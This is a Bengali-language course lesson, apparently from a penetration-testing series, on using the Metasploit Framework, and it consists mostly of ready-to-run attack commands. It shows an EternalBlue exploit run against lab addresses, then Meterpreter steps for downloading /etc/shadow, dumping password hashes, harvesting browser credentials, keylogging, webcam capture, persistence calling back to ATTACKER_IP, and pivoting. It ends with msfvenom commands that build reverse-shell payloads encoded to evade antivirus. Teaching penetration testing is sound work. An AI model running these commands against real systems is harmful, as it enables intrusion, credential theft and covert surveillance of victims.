# ক্লাস ২৯: Metasploit Framework — সম্পূর্ণ গাইড ⚡

## 📌 এই ক্লাসে যা শিখবেন

- Metasploit আর্কিটেকচার ও মডিউল
- Exploit, Payload, Encoder, Auxiliary
- Meterpreter Shell
- Post-Exploitation মডিউল

---

## ১. Metasploit আর্কিটেকচার

```
Modules:
├── Exploits     → দুর্বলতা exploit করার কোড
├── Payloads     → exploit সফল হলে যা চলবে
│   ├── Singles   → একটি মাত্র payload (bind shell)
│   ├── Stagers   → ছোট payload যা stage ডাউনলোড করে
│   └── Stages    → বড় payload (meterpreter)
├── Auxiliary    → স্ক্যানার, ফাজার, ইত্যাদি
├── Encoders     → Payload encode (AV bypass)
├── Nops         → NOP sleds
└── Post         → Post-exploitation modules
```

---

## ২. বেসিক ব্যবহার

```bash
# চালু করুন
msfconsole

# সার্চ
search vsftpd
search type:exploit platform:windows smb
search cve:2017-0144

# মডিউল ব্যবহার
use exploit/windows/smb/ms17_010_eternalblue
info
show options
set RHOSTS 192.168.56.102
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.56.101
exploit

# Auxiliary স্ক্যানার
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 192.168.56.0/24
run
```

---

## ৩. Meterpreter — অ্যাডভান্সড Post-Exploitation Shell

```bash
# File System
ls / dir
cd /home
cat /etc/passwd
download /etc/shadow
upload /tmp/linpeas.sh

# System
sysinfo
getuid
getpid
ps                    # Process list

# Privilege Escalation
getsystem             # Windows auto privesc

# Network
ipconfig / ifconfig
route
portfwd add -l 8080 -p 80 -r 192.168.1.100  # Port forwarding

# Credential Harvesting
hashdump              # SAM hashes (Windows)
run post/multi/gather/firefox_creds
run post/windows/gather/credentials/credential_collector

# Keylogging
keyscan_start
keyscan_dump
keyscan_stop

# Screenshot / Webcam
screenshot
webcam_snap

# Persistence
run persistence -X -i 10 -p 4444 -r ATTACKER_IP

# Pivoting
run autoroute -s 192.168.1.0/24
use auxiliary/server/socks_proxy
set SRVPORT 1080
run
# proxychains nmap ...

# Shell / Channel
shell                 # OS shell
background            # Session background
sessions -l           # Session list
sessions -i 1         # Session interact
```

---

## ৪. msfvenom — Payload Generation

```bash
# Windows
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f exe -o shell.exe

# Linux
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f elf -o shell.elf

# PHP
msfvenom -p php/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f raw -o shell.php

# Python
msfvenom -p python/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f raw -o shell.py

# WAR (Tomcat)
msfvenom -p java/jsp_shell_reverse_tcp LHOST=IP LPORT=4444 -f war -o shell.war

# Encoders (AV bypass)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -e x86/shikata_ga_nai -i 5 -f exe -o encoded.exe
```

---

## ✅ চেকলিস্ট

- [ ] Metasploit মডিউল প্রকারভেদ জানি
- [ ] Exploit সার্চ ও ব্যবহার করতে পারি
- [ ] Meterpreter কমান্ড জানি
- [ ] msfvenom দিয়ে payload তৈরি করতে পারি
- [ ] Pivoting ও port forwarding বুঝি

---

[⬅️ আগের ক্লাস](class-28.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ৩০ — Buffer Overflow](class-30.md)
